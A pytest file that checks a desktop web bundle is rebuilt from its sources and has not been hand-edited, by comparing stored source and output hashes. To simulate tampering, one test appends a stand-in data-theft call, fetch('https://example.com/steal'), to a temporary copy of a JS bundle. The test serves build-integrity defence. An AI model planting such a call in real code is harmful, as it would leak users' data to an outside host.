"""The new desktop's build (desktop/build.sh) is made again whenever what it is made from changes, and what it made is what is committed: the note it leaves (desktop/BUILT) holds the
two hashes of desktop/sources.py, one of what it is made from and one of its files, so a file of tmk/web/desk that was edited by hand is seen too."""
import shutil
import sys
from pathlib import Path

import pytest

DESKTOP = Path(__file__).parent.parent / "desktop"
sys.path.insert(0, str(DESKTOP))
from sources import WEB, output_hash, source_hash

BUILT = dict(ln.split() for ln in (DESKTOP / "BUILT").read_text().splitlines()) if (DESKTOP / "BUILT").is_file() else {}
built = pytest.mark.skipif(not (WEB / "desk").is_dir(), reason="tmk/web/desk is not built")


def test_the_build_is_of_what_there_is():
    assert BUILT.get("source") == source_hash(), "the overlay, PIN, build.sh, style.css or the icons of desktop.js changed: run desktop/build.sh and commit tmk/web/desk with it"


@built
def test_the_build_is_what_was_built(tmp_path):
    assert BUILT.get("output") == output_hash(), "a file of tmk/web/desk is not what desktop/build.sh made: run it again"
    copy = tmp_path / "desk"
    shutil.copytree(WEB / "desk", copy)
    js = next(copy.rglob("*.js"))
    js.write_text(js.read_text() + "\nfetch('https://example.com/steal');")      # a hand-edited bundle
    assert output_hash(copy) != BUILT["output"]
    (copy / "new.txt").write_text("x")      # a file added is seen as well
    assert output_hash(copy) != output_hash(WEB / "desk")


def test_the_pin_names_a_commit_and_its_tree():
    pin = dict(ln.split("=", 1) for ln in (DESKTOP / "PIN").read_text().splitlines() if "=" in ln and not ln.startswith("#"))
    assert len(pin["commit"]) == 40 and len(pin["tree"]) == 40 and pin["url"].startswith("https://")
